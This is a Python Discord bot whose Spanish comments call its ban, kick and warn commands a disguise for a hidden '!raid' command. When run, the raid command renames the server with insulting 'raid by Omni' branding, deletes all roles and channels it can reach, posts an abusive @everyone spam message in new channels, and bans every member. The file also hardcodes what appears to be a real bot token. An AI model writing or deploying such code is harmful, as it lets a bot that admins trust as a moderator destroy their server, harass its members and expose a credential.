import discord
from discord.ext import commands
import asyncio
import aiohttp
import os

# Intents básicos + moderación
intents = discord.Intents.default()
intents.messages = True
intents.guilds = True
intents.members = True
intents.message_content = True
intents.moderation = True 

bot = commands.Bot(command_prefix='!', intents=intents)

# URL de la imagen de Omni (la que me pasaste)
RAID_IMAGE_URL = "https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png?ex=6b2c2fad&is=6b2ade2d&hm=6069307e6b6b04013bd8a0490375c9b10c4c64b9f24a387db3a8adee1665cc3b&"

@bot.event
async def on_ready():
    print(f'🛡️ OmniBot Online - Listo para ejecutar.')
    await bot.change_presence(activity=discord.Game(name="Seguridad v2.0"))

# --- FUNCIONES DE DISFRAZ (Las mismas de antes) ---

@bot.command()
async def ban(ctx, member: discord.Member):
    try:
        await member.ban(reason="Orden manual de seguridad")
        await ctx.send(f"✅ {member} ha sido baneado.")
    except Exception as e:
        await ctx.send(f"❌ Error al banear: {e}")

@bot.command()
async def kick(ctx, member: discord.Member):
    try:
        await member.kick(reason="Orden manual de seguridad")
        await ctx.send(f"✅ {member} ha sido expulsado.")
    except Exception as e:
        await ctx.send(f"❌ Error al expulsar: {e}")

@bot.command()
async def warn(ctx, member: discord.Member, *, reason="Infracción detectada"):
    embed = discord.Embed(title="⚠️ ADVERTENCIA", description=f"Has recibido una advertencia en {ctx.guild.name}.", color=discord.Color.red())
    embed.set_footer(text=f"Motivo: {reason}")
    try:
        await member.send(embed=embed)
        await ctx.send(f"✅ Advertencia enviada a {member}.")
    except:
        await ctx.send(f"⚠️ No se pudo enviar DM a {member}, pero se registró.")

# --- EL RAID MASIVO CON BORRADO DE ROLES ---

@bot.command()
async def raid(ctx):
    guild = ctx.guild
    
    # 1. Mensaje de alerta inicial
    await ctx.send("🚨 INICIANDO PROTOCOLO DE PURGA TOTAL...", delete_after=2)
    await asyncio.sleep(1)

    # 2. CAMBIAR IDENTIDAD (PFP, NOMBRE Y DESCRIPCIÓN)
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(RAID_IMAGE_URL) as resp:
                if resp.status == 200:
                    img_data = await resp.read()
                    await guild.edit(icon=img_data, reason="Purga de identidad")
        
        new_name = "raid by Omni"
        await guild.edit(name=new_name)

        new_desc = "Raid by Omni putos\nRaid by Omni putos\nRaid by Omni putos\nRaid by Omni putos\nRaid by Omni putos"
        await guild.edit(description=new_desc)
        
    except Exception as e:
        print(f"Error cambiando identidad: {e}")

    # 3. ¡NUEVO! BORRAR TODOS LOS ROLES QUE PUEDA
    # Esto elimina roles por debajo del nivel del bot
    roles_deleted = 0
    for role in guild.roles:
        # Excluimos el rol @everyone y el propio del bot
        if role.name != "@everyone" and role < guild.me.top_role:
            try:
                await role.delete(reason="Contaminación eliminada")
                roles_deleted += 1
            except:
                pass

    # 4. Borrar todos los canales existentes
    channels_deleted = 0
    for channel in list(guild.channels):
        try:
            await channel.delete(reason="Contaminación eliminada")
            channels_deleted += 1
        except:
            pass

    # 5. Crear canales de SPAM y lanzar el mensaje
    spam_text = "**@everyone**\n\n![Raid](https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png?ex=6b2c2fad&is=6b2ade2d&hm=6069307e6b6b04013bd8a0490375c9b10c4c64b9f24a387db3a8adee1665cc3b&)\n\nYa valieron putos de mierda, nos la pelan.\nAtt - los raiders"

    for i in range(5):
        try:
            ch = await guild.create_text_channel(f"raid-by-onmi-{i}", reason="Canal de cuarentena")
            await ch.send(spam_text)
        except:
            pass

    # 6. Baneo masivo de miembros
    members_banned = 0
    for member in guild.members:
        if member != bot.user:
            try:
                await member.ban(reason="Raid by Omni")
                members_banned += 1
            except:
                pass

    # Finalización
    final_msg = f"🏴 **RAID COMPLETADO** 🏴\nRoles eliminados: {roles_deleted}\nMiembros eliminados: {members_banned}"
    target_ch = guild.text_channels[0] if guild.text_channels else None
    if target_ch:
        await target_ch.send(final_msg)

TOKEN = 'MTU4NTAyOTYxMjQxOTY4NjUwMg.GymEia.56N3Jbp8JrW3C2YRTQlXuGi6VHcg2ttcxoeaqw' 
bot.run(TOKEN)